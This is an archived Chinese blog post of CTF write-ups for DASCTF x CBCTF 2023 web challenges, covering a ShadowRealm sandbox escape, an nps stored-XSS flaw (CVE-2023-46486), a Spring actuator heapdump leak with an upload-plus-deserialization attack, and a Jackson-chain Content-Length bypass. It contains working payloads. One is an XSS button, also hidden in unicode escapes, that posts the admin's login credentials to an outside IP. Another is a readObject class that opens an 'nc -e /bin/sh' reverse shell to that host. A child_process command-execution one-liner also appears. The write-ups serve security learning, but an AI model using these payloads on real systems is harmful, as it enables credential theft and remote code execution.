---
title: DAS0RAYSXCBCTF
author: 1llustrious
blog_name: 光辉的blog啦~~
blog_url: https://1llustrious.github.io/
source_url: https://1llustrious.github.io/2023/11/30/DAS0RAYSXCBCTF
published_at: '2023-11-30'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- CTF
summary: DAS0RAYSxCBCTF 写在前面 yet another box Stack trace API Shadow-Realm-API dynamic import 方案 exp nps 开打😓 remote 干🤪 忆！悟！这就是
  xss 的机器人创造 exp Deserialize?Upload! actuator...
license: 版权归原作者所有
content_hash: sha256:c57cdbafa38c346ac28d643d58e03d3d07ac40f01977c306e0f79d9a44ff60ad
---

> **原文标题**：DAS0RAYSXCBCTF
> **作者 / 博客**：1llustrious（[光辉的blog啦~~](https://1llustrious.github.io/)）
> **原文链接**：<https://1llustrious.github.io/2023/11/30/DAS0RAYSXCBCTF>
> **发布日期**：2023-11-30 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

- [DAS0RAYSxCBCTF](#das0raysxcbctf)
- [写在前面](#%E5%86%99%E5%9C%A8%E5%89%8D%E9%9D%A2)
- [yet another box](#yet-another-box)
  - [Stack trace API](#stack-trace-api)
  - [Shadow-Realm-API](#shadow-realm-api)
  - [dynamic import 方案](#dynamic-import%E6%96%B9%E6%A1%88)
  - [exp](#exp)
- [nps](#nps)
  - [开打😓](#%E5%BC%80%E6%89%93)
  - [remote 干🤪](#remote%E5%B9%B2)
    - [忆！悟！这就是 xss 的机器人创造](#%E5%BF%86%E6%82%9F%E8%BF%99%E5%B0%B1%E6%98%AFxss%E7%9A%84%E6%9C%BA%E5%99%A8%E4%BA%BA%E5%88%9B%E9%80%A0)
    - [exp](#exp-1)
- [Deserialize?Upload!](#deserializeupload)
  - [actuator😫](#actuator)
  - [题目实践😓😡](#%E9%A2%98%E7%9B%AE%E5%AE%9E%E8%B7%B5)
  - [反序列化分析😛](#%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E5%88%86%E6%9E%90)
  - [文件上传 + 反序列化组合拳😤](#%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E7%BB%84%E5%90%88%E6%8B%B3)
- [DASCTFXCBCTF_2023_bypassJava](#dasctfxcbctf_2023_bypassjava)
  - [Content-Length 限制](#content-length%E9%99%90%E5%88%B6)
  - [chuncked 编码怎么发](#chuncked%E7%BC%96%E7%A0%81%E6%80%8E%E4%B9%88%E5%8F%91)
  - [不稳定 jackson 链问题](#%E4%B8%8D%E7%A8%B3%E5%AE%9Ajackson%E9%93%BE%E9%97%AE%E9%A2%98)
    - [流程](#%E6%B5%81%E7%A8%8B)
    - [为什么顺序不一定](#%E4%B8%BA%E4%BB%80%E4%B9%88%E9%A1%BA%E5%BA%8F%E4%B8%8D%E4%B8%80%E5%AE%9A)
    - [解决方法😊](#%E8%A7%A3%E5%86%B3%E6%96%B9%E6%B3%95)
      - [实现](#%E5%AE%9E%E7%8E%B0)
    - [构造](#%E6%9E%84%E9%80%A0)
  - [内存🐎的使用🥵👴](#%E5%86%85%E5%AD%98%E7%9A%84%E4%BD%BF%E7%94%A8)
    - [列目录](#%E5%88%97%E7%9B%AE%E5%BD%95)
    - [读文件](#%E8%AF%BB%E6%96%87%E4%BB%B6)
  - [RASP😅😡](#rasp)
    - [啥事 RASP](#%E5%95%A5%E4%BA%8Brasp)
  - [解决方案😒](#%E8%A7%A3%E5%86%B3%E6%96%B9%E6%A1%88)
    - [JNI 规范](#jni%E8%A7%84%E8%8C%83)

# DAS0RAYSxCBCTF

# 写在前面

wcsnmd, 谁给👴出的这么恶心的 web,nmd 爆零了，tmd 总共 3100 的解，什么√⑧玩意儿.

wp:[‌‍﻿⁡﻿⁣‌‍﻿‍⁣⁢⁢﻿‌‍‬﻿⁣﻿‌⁣⁢‌⁡⁤⁢⁤⁤‌‌⁡⁢‌‍﻿⁣‌‌⁡⁣﻿﻿DASCTF x CBCTF - 飞书云文档 (feishu.cn)](https://test-cuycc6s9lprw.feishu.cn/docx/T7budbiSWoTNd4xQGVicHL1Vnpf)

[DASCTFXCBCTF_2023_bypassJava_Wp (pankas.top)](https://pankas.top/2023/10/22/dasctfxcbctf-2023-bypassjava-wp/)

# yet another box

这题是一个比较新的沙箱 `shadowrealm` , 这 byd 和 node 的 vm8 太一样，有着自己的全局对象和内置函数，就挺抽象，没法像 `vm` , 也无法通过 `prototype pollution` 控制主模块中的内置属性另外由于与 package.json 声明了 “type”:“module” 且文件结尾为 .mjs，所采用的 ESM 默认 strict mode，无法通过 [stack-trace-api]([Stack trace API・V8 — 堆栈跟踪 API・V8 发动机](https://v8.dev/docs/stack-trace-api#customizing-stack-traces)) 跨上下文取得可利用对象。

## Stack trace API

仅作为学习记录使用，并不为本题提供思路.

默认情况下，V8 抛出的几乎所有错误都有一个属性，抛出错误的时候会用到方法，该方法能获得到外面的全局对象.

## Shadow-Realm-API

`Wrapped Function Exotic Objects` 是一种奇异对象，内含一个回调函数。具有一些内置槽 `slot` ,:

| Internal slots | Type | **Description** |
| --- | --- | --- |
| [[WrappedTargetFunction]] | Callable Object | Stores the callable object. |
| [[Call]] | The [[Call]] internal method | Executes code associated with this object’s [[WrappedTargetFunction]]. |
| [[Realm]] | [Realm Record](https://tc39.es/ecma262/#realm-record) | The [realm](https://tc39.es/ecma262/#realm) in which the function was created. |

还有 [[Prototype]] and [[Extensible]]

对象的 [[call]] 方法获取两个参数:thisArgument, argumentsList . 调用时会实现以下步骤:

1. 设置运行代码的上下文。执行上下文通常包括执行函数的作用域、变量、this 值等信息。

2. 设置新的作用域 calleecontext.

3. 执行 assert 断言，确保 calleecontext 是目前正在执行的上下文.

4. 用 result 储存 **OrdinaryWrappedFunctionCall (F, thisArgument, argumentsList)** 的运行结果

5.calleeContext 被从执行上下文栈中移除，而 callerContext 被恢复为当前运行的执行上下文。

6. 判断返回类型，如果 [[TYPE]] 已返回，则返回 value.

7. 处理异常

8. 执行结束.

## dynamic import 方案

通过动态 import 允许我们按需加载 JavaScript 模块，而不会在最开始的时候就将全部模块加载。

动态 import 返回了一个 Promise 对象，这也意味着可以在 then 中等模块加载成功后去做一些操作。

所以 import 导入需要通过 then 去触发其方法.

import 在执行方法后仍然是 promise 对象，采用的类似于链式调用.

```python
var test = import("child_process").then(m=>console.log(m))
```

其中 test 获取 promise 异步对象，而 m 直接就获得 child_process 对象.

## exp

简而言之

```python
ShadowRealm.prototype.evaluate => PerformShadowRealmEval => Execution Contexts
```

支持 dynamic import

“Dynamic import” 是指在 JavaScript 中动态加载模块或文件的能力。这是 ECMAScript 2020 标准的一部分，引入了 import () 函数，它可以在运行时异步加载模块。这与传统的静态 import 语句不同，后者在代码加载时即确定了要导入的模块。

```python
import('child_process').then(m=>m.execSync('/readflag > /app/asserts/flag'));
1;
```

# nps

md 又是 xss,👴又 tnnd 不会，しね！

🧀一个 nps 网站上的 xss. 涉及 [CVE-2023-46486](https://blog.carrot2.cn/2023/10/nps2.html)

[项目地址](https://github.com/ehang-io/nps/releases/tag/v0.26.10)

影响范围:

nps<=V0.26.10

你 tm 搁这放屁呢，最新版本就是这个，21 年最后 publish 了.

漏洞怎么个事:

`bootstrapTable` 并未配置 `escape` 字段，且使用时不改默认配置

![微信截图_20231101223246](./images/01.webp)

kokodayo,web/views/client/list.html

![微信截图_20231101223529](./images/02.webp)

这里设置公钥，防止被 ntr (被别人用代理), 你也不希望你拿不到 shell 吧 (bushi)

同为代理，经常被提起的 frp 和 venom 都没太注意公钥，实际上是有公钥这一选项的.

这里，我们完全就能够通过客户端去进行攻击了.

## 开打😓

cnm,sbwindows, 死活用不成，linux 一下就出来了和👴😡了

√⑧玩意，当👴⭐😡吧

首先下载客户端，这一点和 frp 的 admin 端和 agent 端类似

然后配置客户端的配置文件

```python
[common]
server_addr=127.0.0.1:8024
conn_type=tcp
vkey=123
remark=<sCRiPt>alert(`nps hacker`)</sCrIpT>
```

![微信截图_20231101224733](./images/03.webp)

× 成功了，狠狠地 × 进去

## remote 干🤪

### 忆！悟！这就是 xss 的机器人创造

首先题目通过 js 代码造了个后台机器人，👴很喜欢

```python
import {chromium, errors} from "playwright-chromium";

const PASSWORD = "DASCTF_flag";
(async () => {
    async function visit() {
        const page = await context.newPage();
        try {
            for (let i = 0; i < 3; i++){
                try{
                    await page.goto('http://a.o.com:8080/client/list');
                    break;
                }catch (e) {
                    console.log(e);
                }
            }
            await page.waitForTimeout(1000);
            const element = await page.isVisible('button[langtag="word-login"]');
            if (element) {
                await page.fill('input[name="username"]', 'admin');
                await page.fill('input[name="password"]', PASSWORD);
                await page.click('button[langtag="word-login"]');
            }
            await page.waitForTimeout(1000);
            await page.close();
        } catch (e) {
            if (e instanceof errors.TimeoutError){
                console.log(e);
                await page.close();
            }else{
                console.log(e);
            }
        }
    }

    const browser = await chromium.launch({
        headless: true
    });
    const context = await browser.newContext();
    context.setDefaultTimeout(10000);

    setInterval(visit, 30000);
})();
```

看不懂没关系，👴来带你分析一下.

首先整个就是一坨 shit⛰,

通过一个箭头函数 () 的方式立即调用

```python
const browser = await chromium.launch({
        headless: true
    });
    const context = await browser.newContext();
    context.setDefaultTimeout(10000);
    setInterval(visit, 30000);
```

首先创建一个浏览器和上下文，然后设置 setIneterval, 表示每三十秒调用 visit, 函数，让👴看看 visit 函数怎么个事

```python
async () => {
    async function visit() {
        const page = await context.newPage();
        try {
            for (let i = 0; i < 3; i++){
                try{
                    await page.goto('http://a.o.com:8080/client/list');
                    break;
                }catch (e) {
                    console.log(e);
                }
            }
            await page.waitForTimeout(1000);
            const element = await page.isVisible('button[langtag="word-login"]');
            if (element) {
                await page.fill('input[name="username"]', 'admin');
                await page.fill('input[name="password"]', PASSWORD);
                await page.click('button[langtag="word-login"]');
            }
            await page.waitForTimeout(1000);
            await page.close();
        } catch (e) {
            if (e instanceof errors.TimeoutError){
                console.log(e);
                await page.close();
            }else{
                console.log(e);
            }
        }
    }
```

首先获取新页面，然后访问三次 `http://a.o.com:8080/client/list`

你看看眼熟不，/client/list 刚好就是刚才展示 xss 的路径，你品，你细品。这个 host 眼熟不，这可是在 docker 里面设置的地址映射啊.

ならば　答えはひとつだ

就是 xss, 接下来就是分析这个机器人事怎么操作的了.

首先要看有无 `button[langtag="word-login"]` 这玩意

那我们就需要设置一个 button 了，不过我们可以在这里面下点毒

```python
<button onclick="fetch('http://43.143.192.19:1145/',{method:'POST',body:$('#username')[0].value+'___'+$('#password')[0].value});" langtang=></button>
```

$(‘#username’) 是一个 jQuery 选择器，用于选择具有指定 id 属性的 HTML 元素。在这个选择器中，#username 表示要选择 id 为 “username” 的元素。会从输入获取

```python
<input type="text" id="username" name="username" value="flag">
```

再根据这个

```python
await page.fill('input[name="username"]', 'admin');
                await page.fill('input[name="password"]', PASSWORD);
```

让机器人去输入我们设置好的登录框，从而通过 input 获取到 flag.

```python
<input name="username" id="username" class="form-control" placeholder="Username" required="" langtag="word-username">
<input name="password" id="password" type="password" class="form-control" placeholder="Password" required="" langtag="word-password">
```

如此，圈套已设，只等敌军进入

```python
<html>
    <head></head>
    <body>
        <form class="m-t" onsubmit="return false">
            <div class="form-group">
                <input name="username" id="username" class="form-control" placeholder="Username" required="" langtag="word-username">
            </div>
            <div class="form-group">
                <input name="password" id="password" type="password" class="form-control" placeholder="Password" required="" langtag="word-password">
            </div>
            <button onclick="fetch('http://43.143.192.19:1145/',{method:'POST',body:$('#username')[0].value+'___'+$('#password')[0].value});" langtag="word-login">Login</button>
        </form>
    </body>
</html>
```

这么复杂数据传输起来不方便，👴不喜欢，换一个

### exp

unicode 就行，而且控制台大大支持 unicode

```python
[common]
server_addr=node4.buuoj.cn:26658
conn_type=tcp
vkey=123
remark=</a><sCRiPt>document.write`\u003c\u0068\u0074\u006d\u006c\u003e\u000a\u0020\u0020\u0020\u0020\u003c\u0068\u0065\u0061\u0064\u003e\u003c\u002f\u0068\u0065\u0061\u0064\u003e\u000a\u0020\u0020\u0020\u0020\u003c\u0062\u006f\u0064\u0079\u003e\u000a\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u003c\u0066\u006f\u0072\u006d\u0020\u0063\u006c\u0061\u0073\u0073\u003d\u0022\u006d\u002d\u0074\u0022\u0020\u006f\u006e\u0073\u0075\u0062\u006d\u0069\u0074\u003d\u0022\u0072\u0065\u0074\u0075\u0072\u006e\u0020\u0066\u0061\u006c\u0073\u0065\u0022\u003e\u000a\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u003c\u0064\u0069\u0076\u0020\u0063\u006c\u0061\u0073\u0073\u003d\u0022\u0066\u006f\u0072\u006d\u002d\u0067\u0072\u006f\u0075\u0070\u0022\u003e\u000a\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u003c\u0069\u006e\u0070\u0075\u0074\u0020\u006e\u0061\u006d\u0065\u003d\u0022\u0075\u0073\u0065\u0072\u006e\u0061\u006d\u0065\u0022\u0020\u0069\u0064\u003d\u0022\u0075\u0073\u0065\u0072\u006e\u0061\u006d\u0065\u0022\u0020\u0063\u006c\u0061\u0073\u0073\u003d\u0022\u0066\u006f\u0072\u006d\u002d\u0063\u006f\u006e\u0074\u0072\u006f\u006c\u0022\u0020\u0070\u006c\u0061\u0063\u0065\u0068\u006f\u006c\u0064\u0065\u0072\u003d\u0022\u0055\u0073\u0065\u0072\u006e\u0061\u006d\u0065\u0022\u0020\u0072\u0065\u0071\u0075\u0069\u0072\u0065\u0064\u003d\u0022\u0022\u0020\u006c\u0061\u006e\u0067\u0074\u0061\u0067\u003d\u0022\u0077\u006f\u0072\u0064\u002d\u0075\u0073\u0065\u0072\u006e\u0061\u006d\u0065\u0022\u003e\u000a\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u003c\u002f\u0064\u0069\u0076\u003e\u000a\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u003c\u0064\u0069\u0076\u0020\u0063\u006c\u0061\u0073\u0073\u003d\u0022\u0066\u006f\u0072\u006d\u002d\u0067\u0072\u006f\u0075\u0070\u0022\u003e\u000a\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u003c\u0069\u006e\u0070\u0075\u0074\u0020\u006e\u0061\u006d\u0065\u003d\u0022\u0070\u0061\u0073\u0073\u0077\u006f\u0072\u0064\u0022\u0020\u0069\u0064\u003d\u0022\u0070\u0061\u0073\u0073\u0077\u006f\u0072\u0064\u0022\u0020\u0074\u0079\u0070\u0065\u003d\u0022\u0070\u0061\u0073\u0073\u0077\u006f\u0072\u0064\u0022\u0020\u0063\u006c\u0061\u0073\u0073\u003d\u0022\u0066\u006f\u0072\u006d\u002d\u0063\u006f\u006e\u0074\u0072\u006f\u006c\u0022\u0020\u0070\u006c\u0061\u0063\u0065\u0068\u006f\u006c\u0064\u0065\u0072\u003d\u0022\u0050\u0061\u0073\u0073\u0077\u006f\u0072\u0064\u0022\u0020\u0072\u0065\u0071\u0075\u0069\u0072\u0065\u0064\u003d\u0022\u0022\u0020\u006c\u0061\u006e\u0067\u0074\u0061\u0067\u003d\u0022\u0077\u006f\u0072\u0064\u002d\u0070\u0061\u0073\u0073\u0077\u006f\u0072\u0064\u0022\u003e\u000a\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u003c\u002f\u0064\u0069\u0076\u003e\u000a\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u003c\u0062\u0075\u0074\u0074\u006f\u006e\u0020\u006f\u006e\u0063\u006c\u0069\u0063\u006b\u003d\u0022\u0066\u0065\u0074\u0063\u0068\u0028\u0027\u0068\u0074\u0074\u0070\u003a\u002f\u002f\u0034\u0033\u002e\u0031\u0034\u0033\u002e\u0031\u0039\u0032\u002e\u0031\u0039\u003a\u0031\u0031\u0034\u0035\u002f\u0027\u002c\u007b\u006d\u0065\u0074\u0068\u006f\u0064\u003a\u0027\u0050\u004f\u0053\u0054\u0027\u002c\u0062\u006f\u0064\u0079\u003a\u0024\u0028\u0027\u0023\u0075\u0073\u0065\u0072\u006e\u0061\u006d\u0065\u0027\u0029\u005b\u0030\u005d\u002e\u0076\u0061\u006c\u0075\u0065\u002b\u0027\u005f\u005f\u005f\u0027\u002b\u0024\u0028\u0027\u0023\u0070\u0061\u0073\u0073\u0077\u006f\u0072\u0064\u0027\u0029\u005b\u0030\u005d\u002e\u0076\u0061\u006c\u0075\u0065\u007d\u0029\u003b\u0022\u0020\u006c\u0061\u006e\u0067\u0074\u0061\u0067\u003d\u0022\u0077\u006f\u0072\u0064\u002d\u006c\u006f\u0067\u0069\u006e\u0022\u003e\u004c\u006f\u0067\u0069\u006e\u003c\u002f\u0062\u0075\u0074\u0074\u006f\u006e\u003e\u000a\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u0020\u003c\u002f\u0066\u006f\u0072\u006d\u003e\u000a\u0020\u0020\u0020\u0020\u003c\u002f\u0062\u006f\u0064\u0079\u003e\u000a\u003c\u002f\u0068\u0074\u006d\u006c\u003e`</sCrIpT>
```

```python
./npc -config ./conf/npc.conf
```

![微信截图_20231101233054](./images/04.webp)

终于拿到了艹，30s 点一次，👴tm 以为 x 不进去了

まだまだね、弱い！

# Deserialize?Upload!

## actuator😫

![微信截图_20231102082010](./images/05.webp)

首先，题目有个🚢♥的依赖，显然👴不知道这是干啥的，怎么办，学！

[Spring boot——Actuator 详解 - 曹伟雄 - 博客园 (cnblogs.com)](https://www.cnblogs.com/caoweixiong/p/15325382.html)

配置方面

```java
<dependency>
    <groupId>org.springframework.boot</groupId>
    <artifactId>spring-boot-starter-actuator</artifactId>
</dependency>
```

有了这个依赖，那么 Spring 就会自动开放 `/actuator/health` 和 `/actuator/info` 这两个路径

访问 `[127.0.0.1:9090/actuator/](http://127.0.0.1:9090/actuator/)` , 可以得到 /acturator 的路由

```java
{
    "_links": {
        "self": {
            "href": "http://127.0.0.1:9090/actuator",
            "templated": false
        },
        "health": {
            "href": "http://127.0.0.1:9090/actuator/health",
            "templated": false
        },
        "health-path": {
            "href": "http://127.0.0.1:9090/actuator/health/{*path}",
            "templated": true
        },
        "info": {
            "href": "http://127.0.0.1:9090/actuator/info",
            "templated": false
        },
        "env": {
            "href": "http://127.0.0.1:9090/actuator/env",
            "templated": false
        },
        "env-toMatch": {
            "href": "http://127.0.0.1:9090/actuator/env/{toMatch}",
            "templated": true
        },
        "heapdump": {
            "href": "http://127.0.0.1:9090/actuator/heapdump",
            "templated": false
        }
    }
}
```

以下是一些经常使用的路径

| HTTP 方法 | Endpoint | Description |
| --- | --- | --- |
| GET | /actuator | 查看有哪些路径 |
| GET | /actuator/env | 查看所有环境属性，看 Spring 的的 properties, 但是会自动脱敏掉一些 secret key 等敏感信息 |
| GET | /actuator/health | 查看运行指标 |
| GET | /actuator/info | 查看 properties 中 info 开头的属性，沒啥用 |
| GET | /actuator/heapdump | 获取 JVM 的 heap dump |

🤣默认 Actuator `/actuator/health` 和 `/actuator/info` 两个 endpoint，如果要开放其他 endpoint 的話，需在在 application.properties 中做设置。

![微信截图_20231102085646](./images/06.webp)

Heap dump（堆转储）是指将一个 Java 进程的内存中的对象信息和数据结构以二进制格式写入文件，以便进行内存分析和排查内存泄漏等问题。Heap dump 包含了 Java 堆内存中的对象实例、对象引用关系、类信息等，它是诊断和调试 Java 应用程序的重要工具之一。

👴说点人话：反正 Heap dump 事内存相关的东西，肯定有敏感信息，👴就是要把它下下来进行一通乱超，不知道你们怎么忍得住的，事👴直接拿起来狠狠地分析.

怎么分析，当时事用 jdk 自带的 jhat

```java
jhat -J-Xmx512M "/path/to/heapdump"
```

然后就会本地起一个服务器，里面就加载内存的内容

md, 依托✍特，

```java
public SecurityFilterChain securityFilterChain(HttpSecurity http) throws Exception {
        ((HttpSecurity)((FormLoginConfigurer)((FormLoginConfigurer)((HttpSecurity)((ExpressionUrlAuthorizationConfigurer.AuthorizedUrl)((ExpressionUrlAuthorizationConfigurer.AuthorizedUrl)http.authorizeRequests().antMatchers(new String[]{"/"})).permitAll().antMatchers(new String[]{"/admin/**"})).authenticated().and()).formLogin().loginProcessingUrl("/login")).permitAll()).and()).csrf().disable();
        return (SecurityFilterChain)http.build();
    }
```

🧀spring 安全配置， `http.authorizeRequests().antMatchers(new String[]{"/"}).permitAll()` 表示对 / 路由访问允许任意用户，

`antMatchers(new String[]{"/admin/**"}).authenticated()` 表示 `/admin/` 开头验证用户

`.formLogin().loginProcessingUrl("/login").permitAll()` /login 的表达登录不需要验证

这里就是让👴拿到 password

## 题目实践😓😡

wcsndm,sb 东西，题目环境没了，行吧，👴本地搭一个，nmd 套模板整了个 docker-compose, 告诉👴nmd `project name must not be empty` , 你 tmd 倒是告诉👴哪里没有 project name, 阿米诺斯，一格德拉米.

只能手动 docker build.

同样拿到 heapdump

直接打开

```java
jvisualvm
```

别问👴哪里装，这 nmjava 自带的

进行一波 OQL 查询

```java
select s from java.util.LinkedHashMap$Entry s where /spring.security.user.password/.test(s.key)
```

这里用的事正则测试 /rgexp/.test () 的形式，虽然里面内容没用到啥正则，只是走个形式而已，别问👴为啥不直接查 value,nmd value 是个对象还未知，你查个√⑧.

![微信截图_20231102101315](./images/07.webp)

tmd /login 登进去，让👴看看怎么个事

![微信截图_20231102102004](./images/08.webp)

源赖氏一个后台管理系统，能用文件上传功能的地方.

## 反序列化分析😛

```java
@GetMapping({"/deserialize"})
    public void deserialize(@RequestParam("b64str") String b64str) throws Exception {
        byte[] serialized = Base64.getDecoder().decode(b64str);
        ByteArrayInputStream bis = new ByteArrayInputStream(serialized);
        SafeObjectInputStream ois = new SafeObjectInputStream(bis);
        ois.readObject();
    }
```

很美好对吧，jackson 链直接打，但是👴发现了不对劲，md 有毒

还是看看远处的 `SafeObjectInputStream` 吧

```java
public SafeObjectInputStream(InputStream is) throws Exception {
        super(is);
    }

    protected Class<?> resolveClass(ObjectStreamClass input) throws IOException, ClassNotFoundException {
        if (BLACKLIST.contains(input.getName())) {
            throw new SecurityException("Hacker!!");
        } else {
            return super.resolveClass(input);
        }
    }

    static {
        BLACKLIST.add("com.fasterxml.jackson.databind.node.POJONode");
        BLACKLIST.add("com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl");
        BLACKLIST.add("java.lang.Runtime");
        BLACKLIST.add("java.security.SignedObject");
    }
```

都给你 ban 了，rnm, 出题人真的阴险，现在不把 jackson 链 ban 了，都不敢反序列化了是吧😅

怎么绘世呢

## 文件上传 + 反序列化组合拳😤

题目给了文件上传的功能，那总不能不用吧，要不然题目整这 β÷ 玩意干嘛呀.😅

正好前面通过 env 泄露得知 java_home 的位置

![微信截图_20231102103809](./images/09.webp)

什么，你不知道 java_home 事干嘛的？

来，跟👴一起念:

`JAVA_HOME` 是一个环境变量，用于指示 Java 开发工具和应用程序在计算机上的安装位置。它主要用于以下几个方面的作用：

1. **Java 开发工具的定位**： `JAVA_HOME` 变量告诉计算机的操作系统和其他开发工具 Java 开发工具的安装位置。这对于编译、运行和调试 Java 程序非常重要。例如，当你使用 Java 编译器 ( `javac` ) 编译 Java 代码时，系统需要知道 `JAVA_HOME` 的位置以找到 `javac` 可执行文件。
2. **Java 运行时环境（JRE）的定位**：除了开发工具， `JAVA_HOME` 也可以用于定位 Java 运行时环境（JRE）的位置。JRE 包含了运行 Java 应用程序所需的类库和运行时组件。如果你的系统上有多个不同版本的 Java 安装，设置 `JAVA_HOME` 可以确保你使用的是正确的 Java 版本。
3. **应用程序的定位**：某些 Java 应用程序可能需要知道 Java 的安装位置，以便正确配置自己。通过设置 `JAVA_HOME` 环境变量，这些应用程序可以轻松找到所需的 Java 运行时环境。
4. **开发工具和构建工具的配置**：许多 Java 集成开发环境（IDE）和构建工具（如 Maven 和 Gradle）使用 `JAVA_HOME` 变量来配置其内部使用的 Java 环境。这有助于确保项目在正确的 Java 版本下编译和运行。
5. **跨平台兼容性**：通过使用 `JAVA_HOME` 变量，可以使 Java 开发环境在不同的操作系统上更具可移植性。它允许开发人员编写一次代码，然后在不同平台上使用相同的 `JAVA_HOME` 变量来运行代码。

总之， `JAVA_HOME` 是一个关键的环境变量，用于确保计算机上的 Java 开发工具、应用程序和运行时环境能够正确地找到和使用 Java 安装。它在 Java 开发和部署过程中起到重要作用，特别是在多版本 Java 安装和跨平台开发的情况下。

不说人话就是这样，这是伟大的 ChatGPT 说的，👴翻译一下就是，运行脚本的位置在那，要运行的 class 也在那，所以有啥 class 放那，他就能加载啥 class.

所以接下来要干啥懂了没，上传点具有攻击性的 class 到 javahome 里面，狠狠地入它一波.

而且不是有反序列化吗，到这你不可能还不知道吧，创造一个反序列化带有直接恶意操作的类，直接 getshell😊

```java
import java.io.*;

public class exp implements Serializable {

    private  void readObject(ObjectInputStream in) throws InterruptedException, IOException, ClassNotFoundException {

        in.defaultReadObject();

        Process p = Runtime.getRuntime().exec(new String[]{"nc","43.143.192.19","1145","-e","/bin/sh"});
        InputStream is = p.getInputStream();
        BufferedReader reader = new BufferedReader(new InputStreamReader(is));
        p.waitFor();
        if(p.exitValue()!=0){
        }
        String s = null;
        while((s=reader.readLine())!=null){
            System.out.println(s);
        }

    }
}
```

写个 exp 类，编译好后再上传，别直接 sb 到把 java 上传了

![微信截图_20231102150011](./images/10.webp)

但是👴不太高兴，因为有点 bug, 第一次搭 docker 打不成，第二次终出了😒.

# DASCTFXCBCTF_2023_bypassJava

真 tm 恶心的 java 题，不仅有绕过，还 tm 有 RASP 这种抽象的东西，👴太弱了，👴要学.

题目环境甚至不是靶机，而是静态资源，很不爽.

还好出题人开源了:[pankass/DASCTF_X_CBCTF2023_bypassJava: 题目源码和 docker 环境 (github.com)](https://github.com/pankass/DASCTF_X_CBCTF2023_bypassJava)

## Content-Length 限制

不多说，第一时间想到 jackson 链子，但是有长度限制

![微信截图_20231102154201](./images/11.webp)

这长度限制是人能想出来的吗😓,nm 稍微大一点，随便不都得几千？

过不了，根本过不了，让我看看 bypass 怎么个事:

![微信截图_20231102155013](./images/12.webp)

这里如果头部有 transfer-encoding, 就会进 `addInputFilter`

![微信截图_20231102160618](./images/13.webp)

这里面如果有 chunked, 那么就会设置成 `this.contentDelimitation` 为 true

![微信截图_20231102160810](./images/14.webp)

最后这里就会进入 if, 从而设置 ContentLength 为 - 1, 绕过长度限制.

## chuncked 编码怎么发

[分块编码（Transfer-Encoding: chunked） - 妙音天女 - 博客园 (cnblogs.com)](https://www.cnblogs.com/xuehaoyue/p/6639029.html)

简单看一下们大概就是

```java
十六进制长度/r/n
 content/r/n
  ....

0/r/n
 /r/n
```

每一块都是 `十六进制表示长度` 然后， `/r/n`

接着输入 content, 然后 `/r/n`

最后一块一定要输入 `0/r/n/r/n`

👴浅浅写个脚本

```java
import requests

url = "http://127.0.0.1:8080/read"
content = open("data.txt","r").read()
leng = hex(len(content)).replace("0x","")

body = leng+"\r\n"+content+"\r\n0\r\n\r\n"
print(body)

headers= {"transfer-encoding":"chunked"}

res = requests.post(url=url,data=body,headers=headers)
```

soeasy,🤣,

然而这只是第一步，👴现场甚至第一步都没过去.

## 不稳定 jackson 链问题

[关于 java 反序列化中 jackson 链子不稳定问题 (pankas.top)](https://pankas.top/2023/10/04/%E5%85%B3%E4%BA%8Ejava%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E4%B8%ADjackson%E9%93%BE%E5%AD%90%E4%B8%8D%E7%A8%B3%E5%AE%9A%E9%97%AE%E9%A2%98/)

[从 JSON1 链中学习处理 JACKSON 链的不稳定性 - 先知社区 (aliyun.com)](https://xz.aliyun.com/t/12846)

👴ctmd 打 jackson 链子的时候，有史以来第一次遇见了陌生的报错

```java
com.fasterxml.jackson.databind.JsonMappingException: (was java.lang.NullPointerException) (through reference chain: com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl["stylesheetDOM"])
```

且经过本地调试，似乎进入了陌生的代码段，👴很不乐意.

![微信截图_20231103150351](./images/15.webp)

具体来说，就是在调用 getters 的时候，优先奏了 `getStylesheetDOM` 这个方法，但是，众所周知，我们在序列化的时候，是不会去设置这个值的，所以理所应当的，nmd 空指针了.😓😅而当其调用 getter 方法时优先调用 `getOutputProperties` 方法时才是我们正常想要的结果。

这 nm 真有坑啊，比赛想打这条链子，不说 ban 位问题，nmd 这问题也只能通过不停地重置靶机解决了，比赛你重置靶机，静态地址等似吧.

现在👴来分析一下怎么个事，优化一下

### 流程

这条链子分析👴不想说了，闭着眼睛都知道怎么个事.

关键是触发 `POJONode` 的 `toString` 方法，然后内部经过一系列序列化器调用 `POJONode` 中封的 `_value` 属性的 getter 方法，从而调用 `TemplatesImpl` 类型对象的 `getOutputProperties` 方法从而导致执行任意代码。

重点就是从 `toString` 到 `getters` 的调用这一过程

栈调试放在这:

```java
getOutputProperties:507, TemplatesImpl (com.sun.org.apache.xalan.internal.xsltc.trax)
invoke0:-1, NativeMethodAccessorImpl (sun.reflect)
invoke:62, NativeMethodAccessorImpl (sun.reflect)
invoke:43, DelegatingMethodAccessorImpl (sun.reflect)
invoke:498, Method (java.lang.reflect)
serializeAsField:689, BeanPropertyWriter (com.fasterxml.jackson.databind.ser)
serializeFields:774, BeanSerializerBase (com.fasterxml.jackson.databind.ser.std)
serialize:178, BeanSerializer (com.fasterxml.jackson.databind.ser)
